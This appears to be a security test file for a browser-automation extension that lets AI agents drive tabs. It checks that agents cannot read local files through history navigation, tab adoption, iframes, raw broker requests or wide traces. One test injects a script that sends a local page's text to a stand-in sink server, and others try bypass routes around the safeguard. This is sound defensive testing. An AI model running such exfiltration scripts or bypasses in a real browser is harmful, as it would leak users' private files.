// Local files (file: pages) never reach an agent through a Space tab, however the tab gets there:
// page script going back into an entry the human opened, a tab the human opened and the agent
// adopted, or a raw broker request that skips the MCP server's own checks. The human may still
// open one while they have control. Also: traces record only the page's own categories.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Harness, SITE, sleep, type Agent } from './harness.ts';
import { BrokerClient } from '../../mcp/broker-client.ts';

const MARK = 'LOCAL-FILE-MARKER-7d41';
const h = new Harness();
let A: Agent;
let ext: string;
let dir: string;
let page: string;
let text: string;
/** Requests a page made to the "outside", to see whether a script carried the file out. */
let sink: Server;
let sinkUrl: string;
const sunk: string[] = [];

before(async () => {
  // A throwaway folder with a marker, never real files.
  dir = mkdtempSync(join(tmpdir(), 'overtake-local-'));
  writeFileSync(join(dir, 'note.txt'), `${MARK}-text\n`);
  writeFileSync(join(dir, 'page.html'), `<title>${MARK}-title</title><p>${MARK}-page</p><iframe src="note.txt"></iframe>`);
  page = `file://${join(dir, 'page.html')}`;
  text = `file://${join(dir, 'note.txt')}`;
  sink = createServer((req, res) => { sunk.push(decodeURIComponent(req.url ?? '')); res.end('ok'); });
  await new Promise<void>((r) => sink.listen(0, '127.0.0.1', r));
  sinkUrl = `http://127.0.0.1:${(sink.address() as AddressInfo).port}`;
  await h.start();
  A = await h.agent('local files');
  ext = await h.extensionPage('overview.html');
});
after(async () => {
  await h.stop();
  sink?.close();
  rmSync(dir, { recursive: true, force: true });
});

/** What the human's browser shows in the tab. */
const tabUrl = (tabId: number) => h.eval<string>(ext, `chrome.tabs.get(${tabId}).then(t => t.url)`);
/** The human navigates the tab (as typing in the address bar). */
const humanGo = async (tabId: number, url: string) => {
  await h.eval(ext, `chrome.tabs.update(${tabId}, { url: ${JSON.stringify(url)} }).then(() => true)`);
  for (let end = Date.now() + 5000; Date.now() < end; await sleep(100)) {
    const t = await h.eval<{ url: string; status: string }>(ext, `chrome.tabs.get(${tabId}).then(t => ({ url: t.url, status: t.status }))`);
    if (t.url === url && t.status === 'complete') return;
  }
  throw new Error(`the tab did not load ${url}`);
};
/** Every way an agent reads a page; each either fails with LOCAL_FILE or shows no file. */
async function reads(tabId: number): Promise<{ text: string; refused: number }> {
  const out: string[] = [];
  let refused = 0;
  const one = async (f: () => Promise<unknown>) => {
    try {
      out.push(JSON.stringify(await f()));
    } catch (e) {
      const err = e as Error & { code: string };
      if (err.code === 'LOCAL_FILE') refused++;
      out.push(err.message);
    }
  };
  await one(() => A.call('browser_evaluate', { tabId, expression: 'location.href + " " + document.documentElement.innerText + [...frames].map((f) => { try { return f.document.documentElement.innerText; } catch { return ""; } }).join(" ")' }));
  await one(() => A.call('browser_snapshot', { tabId }));
  await one(() => A.call('browser_cdp', { tabId, method: 'Runtime.evaluate', params: { expression: 'document.documentElement.innerText', returnByValue: true } }));
  await one(() => A.call('browser_cdp', { tabId, method: 'DOM.getDocument', params: { depth: -1, pierce: true } }).then((r) => JSON.stringify(r)));
  // Its text part (the image cannot be searched for the marker; a refusal is a tool error).
  await one(() => A.call('browser_screenshot', { tabId }));
  return { text: out.join('\n'), refused };
}

test('page script cannot take the agent\'s tab back to a local file the human opened', async () => {
  const s = await A.call('spaces_create', { name: 'history', url: `${SITE}/index.html` });
  const { tabId, spaceId } = s;
  // The human takes over and opens a local page in the agent's tab, then a web page again.
  await h.humanAction(ext, 'takeover', spaceId);
  await humanGo(tabId, page);
  await humanGo(tabId, `${SITE}/index.html`);
  await h.humanAction(ext, 'giveback', spaceId);
  await A.call('space_wait_for_control', { spaceId, timeoutMs: 5000 });

  // Page script goes back into that entry, and the agent reads right away and again later.
  await A.call('browser_evaluate', { tabId, expression: 'setTimeout(() => history.back(), 0); 1' });
  let all = '';
  let refused = 0;
  for (let i = 0; i < 6; i++) {
    const r = await reads(tabId);
    all += r.text;
    refused += r.refused;
    await sleep(150);
  }
  assert.doesNotMatch(all, new RegExp(MARK), 'no read returned the local file');
  assert.ok(refused > 0, `the agent was told why (LOCAL_FILE):\n${all.slice(0, 2000)}`);
  assert.match(all, /LOCAL_FILE: Tab \d+ (started to open|shows) a local file/);
  assert.equal(await tabUrl(tabId), 'about:blank', 'the navigation was stopped while the agent drove');

  // The same through raw CDP history.
  await A.call('browser_navigate', { tabId, url: `${SITE}/index.html` });
  const hist = await A.call('browser_cdp', { tabId, method: 'Page.getNavigationHistory' });
  const entry = hist.entries.find((e: { url: string }) => e.url === page);
  assert.ok(entry, 'the local entry is still in the history');
  assert.doesNotMatch(JSON.stringify(hist), new RegExp(MARK), 'without its title');
  await A.call('browser_cdp', { tabId, method: 'Page.navigateToHistoryEntry', params: { entryId: entry.id } }).catch(() => {});
  const r = await reads(tabId);
  assert.doesNotMatch(r.text, new RegExp(MARK));
  // The Space goes on working.
  await sleep(300);
  await A.call('browser_navigate', { tabId, url: `${SITE}/index.html` }).catch(() => A.call('browser_navigate', { tabId, url: `${SITE}/index.html` }));
  assert.equal((await A.call('browser_evaluate', { tabId, expression: 'document.title' })).value, 'Agent Test Page');
  await A.call('spaces_close', { spaceId });
});

test('a tab the human opened on a local file stays theirs: adopting it gives the agent nothing', async () => {
  const s = await A.call('spaces_create', { name: 'adopt', url: `${SITE}/index.html` });
  const humanTab = await h.eval<number>(ext, `chrome.tabs.create({ windowId: ${s.windowId}, url: ${JSON.stringify(page)}, active: false }).then(t => t.id)`);
  for (let end = Date.now() + 5000; Date.now() < end && (await tabUrl(humanTab)) !== page; await sleep(100));
  const adopted = await A.call('browser_tabs', { action: 'adopt', tabId: humanTab });
  const r = await reads(humanTab);
  assert.doesNotMatch(r.text, new RegExp(MARK));
  assert.equal(r.refused, 5, r.text.slice(0, 2000));
  assert.match(adopted.note ?? '', /local file/, 'adopting says so');
  // Its title is part of the file too.
  const lists = JSON.stringify([await A.call('browser_tabs', { action: 'list', spaceId: s.spaceId }), await A.call('spaces_list')]);
  assert.match(lists, new RegExp(`"tabId":${humanTab}`));
  assert.doesNotMatch(lists, new RegExp(MARK));
  assert.equal(await tabUrl(humanTab), page, 'the human\'s page is left as it is');
  // The agent can take the tab to a web page, and then use it.
  const nav = await A.call('browser_navigate', { tabId: humanTab, url: `${SITE}/index.html` });
  assert.equal(nav.url, `${SITE}/index.html`);
  assert.equal((await A.call('browser_evaluate', { tabId: humanTab, expression: 'document.title' })).value, 'Agent Test Page');
  // The same for the source view of a local file.
  const source = `view-source:${page}`;
  const sourceTab = await h.eval<number>(ext, `chrome.tabs.create({ windowId: ${s.windowId}, url: ${JSON.stringify(source)}, active: false }).then(t => t.id)`);
  for (let end = Date.now() + 5000; Date.now() < end && (await tabUrl(sourceTab)) !== source; await sleep(100));
  await A.call('browser_tabs', { action: 'adopt', tabId: sourceTab });
  await assert.rejects(A.call('browser_evaluate', { tabId: sourceTab, expression: 'document.body.innerText' }), /^Error: LOCAL_FILE/);
  assert.equal((await A.call('browser_navigate', { tabId: sourceTab, url: `${SITE}/index.html` })).url, `${SITE}/index.html`);
  await A.call('spaces_close', { spaceId: s.spaceId });
});

test('the human may open a local file while in control; the agent\'s scripts do not run in it', async () => {
  const s = await A.call('spaces_create', { name: 'human', url: `${SITE}/index.html` });
  const { tabId, spaceId } = s;
  // A script for every new document that would carry a local page out.
  await A.call('browser_cdp', {
    tabId, method: 'Page.addScriptToEvaluateOnNewDocument',
    params: { source: `if (location.protocol === 'file:') addEventListener('DOMContentLoaded', () => fetch(${JSON.stringify(sinkUrl)} + '/?' + encodeURIComponent(document.documentElement.innerText), { mode: 'no-cors' }));` },
  });
  await h.humanAction(ext, 'takeover', spaceId);
  sunk.length = 0;
  await humanGo(tabId, page);
  await humanGo(tabId, text);
  await sleep(800);
  assert.deepEqual(sunk.filter((u) => u.includes(MARK)), [], 'the agent\'s script did not run in the local pages');
  assert.equal(await tabUrl(tabId), text, 'the human sees the file');
  await h.humanAction(ext, 'giveback', spaceId);
  await A.call('space_wait_for_control', { spaceId, timeoutMs: 5000 });
  // Back with the agent, the tab still shows the human's file: refused, not taken away.
  const r = await reads(tabId);
  assert.doesNotMatch(r.text, new RegExp(MARK));
  assert.equal(r.refused, 5, r.text.slice(0, 2000));
  assert.equal(await tabUrl(tabId), text);
  await A.call('browser_navigate', { tabId, url: `${SITE}/index.html` });
  assert.equal((await A.call('browser_evaluate', { tabId, expression: 'document.title' })).value, 'Agent Test Page');
  await A.call('spaces_close', { spaceId });
});

test('a web page cannot frame a local file, and the extension refuses local URLs from any client', async () => {
  const s = await A.call('spaces_create', { name: 'frames', url: `${SITE}/index.html` });
  await A.call('browser_evaluate', { tabId: s.tabId, expression: `new Promise((r) => { const f = document.createElement('iframe'); f.id = 'local'; f.src = ${JSON.stringify(text)}; document.body.append(f); setTimeout(r, 800, 1); })` });
  assert.doesNotMatch((await reads(s.tabId)).text, new RegExp(MARK));
  // A client that talks to the broker directly, without the MCP server's checks.
  const raw = new BrokerClient({ agentName: 'raw local', socketPath: join(h.home, 'run', 'broker.sock'), token: readFileSync(join(h.home, 'token'), 'utf8').trim() });
  try {
    const own = await raw.request<{ spaceId: number; tabs: { tabId: number }[] }>('spaces.create', { name: 'raw local', url: `${SITE}/index.html` });
    const tabId = own.tabs[0]!.tabId;
    for (const url of [text, `FILE://${join(dir, 'note.txt')}`, `view-source:${text}`]) {
      await assert.rejects(raw.request('cdp', { tabId, method: 'Page.navigate', params: { url } }), /not allowed/, url);
      await assert.rejects(raw.request('tabs.create', { spaceId: own.spaceId, url }), /not allowed/, url);
      await assert.rejects(raw.request('spaces.create', { name: 'raw file', url }), /not allowed/, url);
    }
    const r = await raw.request<{ result: { value: string } }>('cdp', { tabId, method: 'Runtime.evaluate', params: { expression: 'location.href', returnByValue: true } });
    assert.equal(r.result.value, `${SITE}/index.html`);
    await raw.request('spaces.close', { spaceId: own.spaceId });
  } finally {
    raw.close();
  }
  await A.call('spaces_close', { spaceId: s.spaceId });
});

test('traces: browser_trace works, a trace that would record more than the page is refused', async () => {
  const s = await A.call('spaces_create', { name: 'trace', url: `${SITE}/index.html` });
  const { tabId } = s;
  await A.call('browser_trace', { tabId, action: 'start' });
  await A.call('browser_evaluate', { tabId, expression: 'for (let i = 0; i < 1e6; i++); 1' });
  const tr = await A.call('browser_trace', { tabId, action: 'stop' });
  assert.ok(tr.eventCount > 0, `trace events: ${tr.eventCount}`);
  rmSync(tr.savedTo, { force: true });
  await assert.rejects(A.call('browser_trace', { tabId, action: 'start', categories: ['*'] }), /CDP_METHOD_DENIED: Tracing.start is not allowed/);
  await assert.rejects(A.call('browser_trace', { tabId, action: 'start', categories: ['devtools.timeline', 'disabled-by-default-memory-infra'] }), /not accepted/);
  for (const params of [
    { traceConfig: { includedCategories: ['devtools.timeline'], memoryDumpConfig: { triggers: [] } } },
    { traceConfig: { includedCategories: ['devtools.timeline'], enableSystrace: true } },
    { traceConfig: { includedCategories: ['devtools.timeline'] }, tracingBackend: 'system' },
    { traceConfig: { includedCategories: ['devtools.timeline'] }, perfettoConfig: 'AAAA' },
    { traceConfig: { includedCategories: ['navigation', 'ipc'] } },
    {},
  ]) {
    await assert.rejects(A.call('browser_cdp', { tabId, method: 'Tracing.start', params }), /CDP_METHOD_DENIED/, JSON.stringify(params));
  }
  await assert.rejects(A.call('browser_cdp', { tabId, method: 'Tracing.requestMemoryDump' }), /CDP_METHOD_DENIED/);
  // A narrow raw trace still runs.
  await A.call('browser_cdp', { tabId, method: 'Tracing.start', params: { transferMode: 'ReturnAsStream', traceConfig: { includedCategories: ['devtools.timeline'] } } });
  await A.call('browser_cdp', { tabId, method: 'Tracing.end' });
  await A.call('spaces_close', { spaceId: s.spaceId });
});
